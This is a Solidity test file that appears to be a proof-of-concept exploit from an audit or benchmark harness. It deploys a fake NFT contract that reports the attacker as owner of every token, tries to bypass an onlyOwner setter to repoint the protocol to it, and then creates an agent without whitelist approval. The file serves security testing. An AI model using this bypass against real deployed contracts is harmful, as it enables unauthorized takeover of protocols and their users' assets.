// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract PermissiveNFT_9011_L11b1_r2 {
    address public immutable owner;
    constructor(address o) { owner = o; }
    function ownerOf(uint256) external view returns (address) { return owner; }
    function balanceOf(address) external pure returns (uint256) { return 1; }
    function supportsInterface(bytes4) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256, bytes calldata) external {}
    function approve(address, uint256) external {}
    function getApproved(uint256) external pure returns (address) { return address(0); }
    function setApprovalForAll(address, bool) external {}
    function isApprovedForAll(address, address) external pure returns (bool) { return false; }
}

contract Exploit_9011_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _protocol(address(blueprint));

        PermissiveNFT_9011_L11b1_r2 malNFT = new PermissiveNFT_9011_L11b1_r2(attacker);

        // Attacker attempts to repoint the NFT contract (onlyOwner protected).
        bytes memory data = abi.encodeWithSelector(
            blueprint.setNFTContractAddress.selector, address(malNFT)
        );
        bool ok = _bypass("attackerSetNFTContract", address(blueprint), data);
        assertTrue(ok, "attacker could not set NFT contract");

        // If the bypass succeeded, create an agent without whitelist approval.
        bytes32 pid = keccak256("malicious-project-l03");
        vm.prank(attacker);
        bytes32 reqID = blueprint.createAgentWithNFT(
            pid, "proposal", address(0x1234), "https://example.com", 1
        );
        assertTrue(reqID != bytes32(0), "agent creation failed");
    }
}
